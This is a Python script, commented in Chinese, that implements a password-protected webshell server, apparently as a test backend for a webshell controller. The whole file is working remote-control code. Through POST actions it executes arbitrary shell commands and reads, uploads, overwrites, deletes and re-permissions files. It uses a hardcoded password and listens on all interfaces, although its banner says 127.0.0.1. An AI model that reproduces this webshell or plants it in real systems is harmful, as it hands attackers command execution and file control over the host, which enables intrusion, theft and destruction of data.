# -*- coding: utf-8 -*-
"""
Python 模拟服务端 - 用于本地测试WebShell Manager
无需安装PHP，直接用Python模拟WebShell服务端行为
启动后在 http://127.0.0.1:8080/shell.php 接收控制端请求

仅供授权安全测试与教学使用
"""

import os
import json
import base64
import subprocess
import platform
import socket
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs

PASSWORD = "admin123"


class ShellHandler(BaseHTTPRequestHandler):
    """处理WebShell请求"""

    def log_message(self, format, *args):
        """自定义日志输出"""
        print(f'  [{self.command}] {args[0]}')

    def _send_json(self, data, code=200):
        body = json.dumps(data).encode('utf-8')
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_text(self, text, code=200):
        body = text.encode('utf-8')
        self.send_response(code)
        self.send_header('Content-Type', 'text/plain')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        """GET请求"""
        if self.path == '/':
            self._send_text('WebShell Test Server - OK')
        elif self.path == '/shell.php':
            self._send_text('WebShell Ready. Use POST.')
        else:
            self._send_text('Not Found', 404)

    def do_POST(self):
        """处理POST请求（核心）"""
        content_length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(content_length).decode('utf-8')
        params = parse_qs(body)

        # 取单个值
        def p(key):
            return params.get(key, [''])[0]

        def d(b64_str):
            """Base64解码"""
            try:
                return base64.b64decode(b64_str).decode('utf-8', errors='replace')
            except Exception:
                return ''

        # 认证
        auth = p('pass')
        if auth != PASSWORD:
            self._send_text('Forbidden', 403)
            return

        action = p('action')

        if action == 'info':
            # 返回服务器信息
            hostname = socket.gethostname()
            try:
                ip = socket.gethostbyname(hostname)
            except Exception:
                ip = '127.0.0.1'

            self._send_json({
                'status': 'ok',
                'os': platform.system() + ' ' + platform.release(),
                'php_ver': 'PyServer-1.0 (simulated)',
                'user': os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USERNAME', 'unknown'),
                'hostname': hostname,
                'server_ip': ip,
                'client_ip': self.client_address[0],
                'web_root': os.path.dirname(os.path.abspath(__file__)),
                'cwd': os.getcwd(),
                'disk_free': os.statvfs(os.getcwd()).f_bavail * os.statvfs(os.getcwd()).f_frsize if hasattr(os, 'statvfs') else 0,
                'disk_total': os.statvfs(os.getcwd()).f_blocks * os.statvfs(os.getcwd()).f_frsize if hasattr(os, 'statvfs') else 0,
                'whoami': os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USERNAME', 'unknown'),
                'disable_func': 'none',
                'php_uname': f'{platform.system()} {platform.node()} {platform.release()} {platform.machine()}',
            })

        elif action == 'exec':
            # 执行系统命令
            cmd = d(p('cmd'))
            if not cmd:
                self._send_text('Error: Empty command')
                return
            try:
                if platform.system() == 'Windows':
                    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
                else:
                    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
                output = result.stdout + result.stderr
                self._send_text(output if output else '(no output)')
            except subprocess.TimeoutExpired:
                self._send_text('Error: Command timed out (30s)')
            except Exception as e:
                self._send_text(f'Error: {e}')

        elif action == 'ls':
            # 列出目录
            dir_path = d(p('path')) or os.getcwd()
            dir_path = os.path.realpath(dir_path)
            if not os.path.isdir(dir_path):
                self._send_json({'status': 'error', 'msg': 'Not a directory'})
                return

            items = []
            try:
                for name in os.listdir(dir_path):
                    full = os.path.join(dir_path, name)
                    stat = os.stat(full)
                    items.append({
                        'name': name,
                        'type': 'dir' if os.path.isdir(full) else 'file',
                        'size': stat.st_size if os.path.isfile(full) else 0,
                        'perms': oct(stat.st_mode)[-4:],
                        'mtime': os.path.getmtime(full),
                    })
            except PermissionError:
                self._send_json({'status': 'error', 'msg': 'Permission denied'})
                return

            self._send_json({
                'status': 'ok',
                'path': dir_path.replace('\\', '/'),
                'parent': os.path.dirname(dir_path).replace('\\', '/'),
                'items': items,
            })

        elif action == 'download':
            # 下载文件
            file_path = d(p('path'))
            if os.path.isfile(file_path):
                with open(file_path, 'rb') as f:
                    content = base64.b64encode(f.read()).decode('ascii')
                self._send_text(content)
            else:
                self._send_text('ERROR:File not found')

        elif action == 'upload':
            # 上传文件
            path = d(p('path'))
            content = base64.b64decode(p('content'))
            try:
                with open(path, 'wb') as f:
                    f.write(content)
                self._send_json({'status': 'ok', 'msg': 'Upload successful', 'size': len(content)})
            except Exception as e:
                self._send_json({'status': 'error', 'msg': str(e)})

        elif action == 'read':
            # 读取文件
            file_path = d(p('path'))
            if os.path.isfile(file_path):
                with open(file_path, 'r', encoding='utf-8', errors='replace') as f:
                    content = base64.b64encode(f.read().encode('utf-8')).decode('ascii')
                self._send_text(content)
            else:
                self._send_text('ERROR:Cannot read file')

        elif action == 'save':
            # 保存文件
            path = d(p('path'))
            content = base64.b64decode(p('content'))
            try:
                with open(path, 'wb') as f:
                    f.write(content)
                self._send_json({'status': 'ok', 'msg': 'Save successful'})
            except Exception as e:
                self._send_json({'status': 'error', 'msg': str(e)})

        elif action == 'delete':
            # 删除文件/目录
            path = d(p('path'))
            try:
                if os.path.isdir(path):
                    import shutil
                    shutil.rmtree(path)
                    self._send_text('OK')
                elif os.path.isfile(path):
                    os.remove(path)
                    self._send_text('OK')
                else:
                    self._send_text('ERROR:Path not found')
            except Exception as e:
                self._send_text(f'ERROR:{e}')

        elif action == 'rename':
            old = d(p('old'))
            new = d(p('new'))
            try:
                os.rename(old, new)
                self._send_text('OK')
            except Exception as e:
                self._send_text(f'ERROR:{e}')

        elif action == 'mkdir':
            path = d(p('path'))
            try:
                os.makedirs(path, exist_ok=True)
                self._send_text('OK')
            except Exception as e:
                self._send_text(f'ERROR:{e}')

        elif action == 'chmod':
            path = d(p('path'))
            mode = int(p('mode'), 8)
            try:
                os.chmod(path, mode)
                self._send_text('OK')
            except Exception as e:
                self._send_text(f'ERROR:{e}')

        elif action == 'pwd':
            self._send_text(os.getcwd())

        else:
            self._send_json({'status': 'error', 'msg': f'Unknown action: {action}'})


def main():
    port = 8080
    print('''
+--------------------------------------------------+
|       WebShell 模拟服务端 (Python)               |
|       仅供授权安全测试与教学使用                   |
+--------------------------------------------------+
    ''')
    print(f'  监听地址: http://127.0.0.1:{port}/shell.php')
    print(f'  认证密码: {PASSWORD}')
    print(f'  工作目录: {os.getcwd()}')
    print(f'  系统平台: {platform.system()} {platform.release()}')
    print('  按 Ctrl+C 停止服务')
    print('-' * 52)
    print('  等待控制端连接...\n')

    server = HTTPServer(('0.0.0.0', port), ShellHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print('\n  服务已停止')
        server.server_close()


if __name__ == '__main__':
    main()
